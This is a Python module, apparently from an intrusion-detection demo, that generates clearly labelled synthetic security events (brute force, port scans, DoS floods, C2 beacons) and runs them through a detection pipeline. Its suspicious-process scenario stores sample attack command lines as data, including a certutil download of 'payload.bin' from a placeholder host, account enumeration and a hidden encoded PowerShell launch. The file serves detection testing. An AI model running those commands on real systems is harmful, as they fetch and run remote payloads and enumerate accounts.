import socket
from datetime import datetime, timedelta, timezone
from typing import Any
from sqlalchemy.orm import Session

from models import AuditLog
from security.pipeline import process_raw_event

LOCAL_HOST = socket.gethostname() or "WORKSTATION-01"

SCENARIOS = [
    {
        "id": "repeated_auth_failures",
        "name": "Repeated Auth Failures",
        "description": "Simulates repeated failed logins (Event ID 4625) to test normalization, correlation, and brute-force scoring.",
        "default_target_ip": "198.51.100.24",
        "default_target_port": 3389,
    },
    {
        "id": "suspicious_network_communication",
        "name": "DDoS / Network C2",
        "description": "Simulates high-rate DDoS/C2 traffic to test 70-feature CIC-IDS2017 detection, firewall block, and verification.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 4444,
    },
    {
        "id": "unusual_process_activity",
        "name": "Unusual Process Activity",
        "description": "Simulates suspicious PowerShell/script execution (Event ID 4688) to test anomaly scoring and TreeSHAP explanation.",
        "default_target_ip": "198.51.100.55",
        "default_target_port": 8443,
    },
    {
        "id": "combined_incident",
        "name": "Combined Multi-Stage Attack",
        "description": "Simulates PortScan -> Auth Brute Force -> Unusual Process -> DDoS/C2 in one correlated incident.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 4444,
    },
    {
        "id": "portscan_probe",
        "name": "PortScan Recon",
        "description": "Simulates rapid TCP port probing (CIC-IDS2017 PortScan profile) against local services.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 22,
    },
    {
        "id": "dos_hulk_flood",
        "name": "DoS Hulk HTTP Flood",
        "description": "Simulates sustained HTTP DoS Hulk traffic with large payload bursts and high anomaly score.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 80,
    },
    {
        "id": "ssh_patator",
        "name": "SSH-Patator Brute Force",
        "description": "Simulates automated SSH credential brute-forcing on port 22 (CIC-IDS2017 SSH-Patator profile).",
        "default_target_ip": "198.51.100.24",
        "default_target_port": 22,
    },
    {
        "id": "ftp_patator",
        "name": "FTP-Patator Brute Force",
        "description": "Simulates automated FTP dictionary attacks on port 21 (CIC-IDS2017 FTP-Patator profile).",
        "default_target_ip": "198.51.100.24",
        "default_target_port": 21,
    },
]


def _flow_ddos(base_t: float, port: int) -> dict[str, Any]:
    return {
        "destination_port": port,
        "protocol": "TCP",
        "duration": 2.0,
        "fwd_lengths": [20, 20, 20, 20, 20],
        "bwd_lengths": [1460, 1460, 4380, 4380, 10],
        "fwd_times": [base_t, base_t + 0.2, base_t + 0.4, base_t + 0.6, base_t + 0.8],
        "bwd_times": [base_t + 1.0, base_t + 1.2, base_t + 1.4, base_t + 1.6, base_t + 2.0],
        "all_times": [
            base_t, base_t + 0.2, base_t + 0.4, base_t + 0.6, base_t + 0.8,
            base_t + 1.0, base_t + 1.2, base_t + 1.4, base_t + 1.6, base_t + 2.0,
        ],
        "flags": {"fin": 0, "syn": 0, "rst": 0, "psh": 0, "ack": 1, "urg": 0, "cwe": 0, "ece": 0},
        "fwd_psh": 0,
        "fwd_urg": 0,
        "fwd_header_len": 100,
        "bwd_header_len": 100,
        "init_fwd_win": 256,
        "init_bwd_win": 229,
        "act_data_pkt_fwd": 4,
        "min_seg_size_forward": 20,
    }


def _flow_portscan(base_t: float, port: int = 22) -> dict[str, Any]:
    return {
        "destination_port": port,
        "protocol": "TCP",
        "duration": 0.00005,
        "fwd_lengths": [2],
        "bwd_lengths": [6],
        "fwd_times": [base_t],
        "bwd_times": [base_t + 0.00005],
        "all_times": [base_t, base_t + 0.00005],
        "flags": {"fin": 0, "syn": 0, "rst": 0, "psh": 1, "ack": 1, "urg": 0, "cwe": 0, "ece": 0},
        "fwd_psh": 0,
        "fwd_urg": 0,
        "fwd_header_len": 24,
        "bwd_header_len": 20,
        "init_fwd_win": 1024,
        "init_bwd_win": 0,
        "act_data_pkt_fwd": 0,
        "min_seg_size_forward": 24,
    }


def _flow_dos_hulk(base_t: float, port: int = 80) -> dict[str, Any]:
    return {
        "destination_port": port,
        "protocol": "TCP",
        "duration": 85.0,
        "fwd_lengths": [0, 350, 0, 0, 0, 0, 0],
        "bwd_lengths": [0, 0, 1460, 4380, 5755, 0, 0],
        "fwd_times": [base_t, base_t + 0.01, base_t + 0.02, base_t + 0.03, base_t + 85.0, base_t + 85.01, base_t + 85.02],
        "bwd_times": [base_t + 0.005, base_t + 0.015, base_t + 0.025, base_t + 0.035, base_t + 0.045, base_t + 85.015, base_t + 85.025],
        "all_times": [
            base_t, base_t + 0.005, base_t + 0.01, base_t + 0.015, base_t + 0.02, base_t + 0.025,
            base_t + 0.03, base_t + 0.035, base_t + 0.045, base_t + 85.0, base_t + 85.01,
            base_t + 85.015, base_t + 85.02, base_t + 85.025,
        ],
        "flags": {"fin": 1, "syn": 0, "rst": 0, "psh": 0, "ack": 0, "urg": 0, "cwe": 0, "ece": 0},
        "fwd_psh": 0,
        "fwd_urg": 0,
        "fwd_header_len": 224,
        "bwd_header_len": 224,
        "init_fwd_win": 274,
        "init_bwd_win": 235,
        "act_data_pkt_fwd": 1,
        "min_seg_size_forward": 32,
    }


def _flow_ssh_patator(base_t: float, port: int = 22) -> dict[str, Any]:
    fwd_t = [base_t + j * 0.5 for j in range(22)]
    bwd_t = [base_t + 0.1 + j * 0.35 for j in range(33)]
    return {
        "destination_port": port,
        "protocol": "TCP",
        "duration": 12.0,
        "fwd_lengths": [0, 41, 20, 64, 152] + [64] * 16 + [0],
        "bwd_lengths": [0, 41, 64, 152] + [64] * 28 + [0],
        "fwd_times": fwd_t,
        "bwd_times": bwd_t,
        "all_times": sorted(fwd_t + bwd_t),
        "flags": {"fin": 0, "syn": 0, "rst": 0, "psh": 1, "ack": 0, "urg": 0, "cwe": 0, "ece": 0},
        "fwd_psh": 0,
        "fwd_urg": 0,
        "fwd_header_len": 712,
        "bwd_header_len": 1064,
        "init_fwd_win": 29200,
        "init_bwd_win": 247,
        "act_data_pkt_fwd": 16,
        "min_seg_size_forward": 32,
    }


def _flow_ftp_patator(base_t: float, port: int = 21) -> dict[str, Any]:
    fwd_t = [base_t + j * 0.9 for j in range(10)]
    bwd_t = [base_t + 0.1 + j * 0.6 for j in range(15)]
    return {
        "destination_port": port,
        "protocol": "TCP",
        "duration": 9.0,
        "fwd_lengths": [0] + [14] * 8 + [0],
        "bwd_lengths": [0] + [34] * 13 + [0],
        "fwd_times": fwd_t,
        "bwd_times": bwd_t,
        "all_times": sorted(fwd_t + bwd_t),
        "flags": {"fin": 0, "syn": 0, "rst": 0, "psh": 1, "ack": 0, "urg": 0, "cwe": 0, "ece": 0},
        "fwd_psh": 0,
        "fwd_urg": 0,
        "fwd_header_len": 328,
        "bwd_header_len": 488,
        "init_fwd_win": 29200,
        "init_bwd_win": 227,
        "act_data_pkt_fwd": 8,
        "min_seg_size_forward": 32,
    }


def list_scenarios() -> list[dict]:
    return SCENARIOS


def run_demo_simulation(
    db: Session,
    scenario: str,
    target_ip: str = "198.51.100.42",
    target_port: int = 4444,
    event_count: int = 5,
) -> dict[str, Any]:
    """
    Demo Simulator Mode: generates clearly labelled synthetic events (mode='simulated',
    data_label='Simulated / test') and feeds them through the exact same pipeline as Live Mode.
    """
    sc_key = scenario.strip().lower()
    now = datetime.now(timezone.utc)
    raw_events: list[dict] = []

    if sc_key in ("repeated_auth_failures", "repeated auth failures", "repeated authentication failures"):
        scenario_title = "Repeated Auth Failures"
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 4)).isoformat()
            raw_events.append({
                "external_event_id": f"SIM-AUTH-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Auth)",
                "event_type": "Failed Authentication (4625)",
                "category": "Brute Force / Auth Failure",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 51000 + i,
                "destination_port": target_port or 3389,
                "protocol": "WINLOG",
                "username": "administrator" if i % 2 == 0 else "svc_backup",
                "event_code": "4625",
                "details": f"[SIMULATED] Repeated logon failure #{i+1} from {target_ip}",
            })

    elif sc_key in ("suspicious_network_communication", "suspicious network c2", "ddos / network c2", "suspicious network communication"):
        scenario_title = "DDoS / Network C2"
        eff_port = target_port or 4444
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 3)).isoformat()
            base_t = now.timestamp() - (event_count - i) * 3
            raw_events.append({
                "external_event_id": f"SIM-NET-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "Outbound Beaconing / DDoS Flow",
                "category": "DDoS",
                "severity": "Critical",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "source_port": 54210 + i,
                "destination_port": eff_port,
                "protocol": "TCP",
                "details": f"[SIMULATED] Outbound DDoS/C2 flow #{i+1} to {target_ip}:{eff_port}",
                "flow_telemetry": _flow_ddos(base_t, eff_port),
            })

    elif sc_key in ("unusual_process_activity", "unusual process activity"):
        scenario_title = "Unusual Process Activity"
        cmds = [
            ("powershell.exe", "-NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA..."),
            ("cmd.exe", "/c whoami && net user && certutil -urlcache -f http://198.51.100.55/payload.bin"),
            ("mshta.exe", "C:\\Users\\Public\\Temp\\updater.hta"),
        ]
        for i in range(max(3, event_count)):
            pname, cmd_args = cmds[i % len(cmds)]
            ts = (now - timedelta(seconds=(event_count - i) * 5)).isoformat()
            raw_events.append({
                "external_event_id": f"SIM-PROC-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Process)",
                "event_type": "Process Creation (4688)",
                "category": "Unusual Process Execution",
                "severity": "High",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "destination_port": target_port or 8443,
                "protocol": "HOST",
                "process_name": pname,
                "username": "WORKSTATION\\User",
                "event_code": "4688",
                "details": f"[SIMULATED] Suspicious process '{pname}' args: {cmd_args}",
            })

    elif sc_key in ("portscan_probe", "portscan recon", "portscan"):
        scenario_title = "PortScan Recon"
        eff_port = 22 if target_port in (None, 4444) else target_port
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 2)).isoformat()
            base_t = now.timestamp() - (event_count - i) * 2
            raw_events.append({
                "external_event_id": f"SIM-SCAN-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "PortScan Probe",
                "category": "PortScan",
                "severity": "Medium",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 49100 + i,
                "destination_port": eff_port,
                "protocol": "TCP",
                "details": f"[SIMULATED] TCP PortScan probe #{i+1} from {target_ip} -> port {eff_port}",
                "flow_telemetry": _flow_portscan(base_t, eff_port),
            })

    elif sc_key in ("dos_hulk_flood", "dos hulk http flood", "dos hulk"):
        scenario_title = "DoS Hulk HTTP Flood"
        eff_port = 80 if target_port in (None, 4444) else target_port
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 3)).isoformat()
            base_t = now.timestamp() - (event_count - i) * 3
            raw_events.append({
                "external_event_id": f"SIM-HULK-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "DoS Hulk HTTP Flood",
                "category": "DoS Hulk",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 52100 + i,
                "destination_port": eff_port,
                "protocol": "TCP",
                "details": f"[SIMULATED] DoS Hulk HTTP flood #{i+1} from {target_ip} -> port {eff_port}",
                "flow_telemetry": _flow_dos_hulk(base_t, eff_port),
            })

    elif sc_key in ("ssh_patator", "ssh-patator brute force", "ssh-patator"):
        scenario_title = "SSH-Patator Brute Force"
        eff_port = 22 if target_port in (None, 4444) else target_port
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 3)).isoformat()
            base_t = now.timestamp() - (event_count - i) * 3
            raw_events.append({
                "external_event_id": f"SIM-SSHP-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "SSH-Patator Brute Force",
                "category": "SSH-Patator",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 53100 + i,
                "destination_port": eff_port,
                "protocol": "TCP",
                "details": f"[SIMULATED] SSH-Patator credential burst #{i+1} from {target_ip} -> port {eff_port}",
                "flow_telemetry": _flow_ssh_patator(base_t, eff_port),
            })

    elif sc_key in ("ftp_patator", "ftp-patator brute force", "ftp-patator"):
        scenario_title = "FTP-Patator Brute Force"
        eff_port = 21 if target_port in (None, 4444) else target_port
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 3)).isoformat()
            base_t = now.timestamp() - (event_count - i) * 3
            raw_events.append({
                "external_event_id": f"SIM-FTPP-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "FTP-Patator Brute Force",
                "category": "FTP-Patator",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 53200 + i,
                "destination_port": eff_port,
                "protocol": "TCP",
                "details": f"[SIMULATED] FTP-Patator dictionary attack #{i+1} from {target_ip} -> port {eff_port}",
                "flow_telemetry": _flow_ftp_patator(base_t, eff_port),
            })

    elif sc_key in ("combined_incident", "combined multi-stage attack", "combined incident"):
        scenario_title = "Combined Multi-Stage Attack"
        base_t = now.timestamp()
        stage_events = [
            {
                "source": "Demo Simulator (Network)",
                "event_type": "PortScan Probe",
                "category": "PortScan",
                "severity": "Medium",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 49110,
                "destination_port": 22,
                "protocol": "TCP",
                "details": f"[SIMULATED] Stage 1 Reconnaissance from {target_ip}",
                "flow_telemetry": _flow_portscan(base_t, 22),
            },
            {
                "source": "Demo Simulator (Auth)",
                "event_type": "Failed Authentication (4625)",
                "category": "Brute Force / Auth Failure",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 51200,
                "destination_port": 3389,
                "protocol": "WINLOG",
                "username": "administrator",
                "event_code": "4625",
                "details": f"[SIMULATED] Stage 2 Brute Force from {target_ip}",
            },
            {
                "source": "Demo Simulator (Process)",
                "event_type": "Process Creation (4688)",
                "category": "Unusual Process Execution",
                "severity": "High",
                "source_ip": "10.0.0.15",
                "destination_ip": "10.0.0.15",
                "process_name": "powershell.exe",
                "username": "WORKSTATION\\User",
                "event_code": "4688",
                "protocol": "HOST",
                "details": "[SIMULATED] Stage 3 Encoded PowerShell payload execution",
            },
            {
                "source": "Demo Simulator (Network)",
                "event_type": "Outbound Beaconing / DDoS Flow",
                "category": "DDoS",
                "severity": "Critical",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "source_port": 55020,
                "destination_port": target_port or 4444,
                "protocol": "TCP",
                "details": f"[SIMULATED] Stage 4 Outbound DDoS/C2 beacon to {target_ip}:{target_port or 4444}",
                "flow_telemetry": _flow_ddos(base_t, target_port or 4444),
            },
        ]
        for idx, base_ev in enumerate(stage_events):
            ev_copy = dict(base_ev)
            ev_copy["external_event_id"] = f"SIM-COMB-{int(now.timestamp()*1000)}-{idx}"
            ev_copy["timestamp"] = (now - timedelta(seconds=(len(stage_events) - idx) * 6)).isoformat()
            ev_copy["host"] = LOCAL_HOST
            raw_events.append(ev_copy)
    else:
        raise ValueError(f"Unknown demo scenario: {scenario}")

    created_events = []
    incidents_touched: dict[int, dict] = {}

    for raw in raw_events:
        ev_row, incident = process_raw_event(
            db,
            raw,
            mode="simulated",
            scenario_name=scenario_title,
        )
        created_events.append(ev_row.to_dict())
        if incident:
            incidents_touched[incident.id] = incident.to_dict(include_details=True)

    db.add(
        AuditLog(
            actor="demo_simulator",
            action="DEMO_SIMULATION_RUN",
            entity_type="Scenario",
            mode="simulated",
            details=f"Simulated '{scenario_title}' ({len(created_events)} events)",
            metadata_json={"target_ip": target_ip, "target_port": target_port, "incidents": list(incidents_touched.keys())},
        )
    )
    db.commit()

    return {
        "scenario": scenario_title,
        "mode": "simulated",
        "data_label": "Simulated / test",
        "disclaimer": "Simulated test events only — not real attacks.",
        "events_generated": len(created_events),
        "events": created_events,
        "incidents": list(incidents_touched.values()),
    }
